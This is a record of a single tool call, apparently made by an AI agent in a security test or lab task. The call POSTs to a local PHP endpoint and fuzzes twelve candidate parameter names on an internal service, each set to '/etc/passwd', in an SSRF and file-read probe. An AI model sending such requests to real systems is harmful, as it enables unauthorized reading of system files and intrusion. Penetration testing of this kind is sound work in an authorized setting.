# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"http://skumodel:4455/sku_read?{{params(k)}}=/etc/passwd"},"fuzztag":true,"identifier":"","max-body-size":0,"max-requests":12,"method":"POST","regexp-match":"Phar file not found","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"k":["p","f","phar_path","pharpath","filepath","file_path","filename","load","read","src","archive","datafile"]}},"identifier":"fuzz_sku_read_param_names"}
```

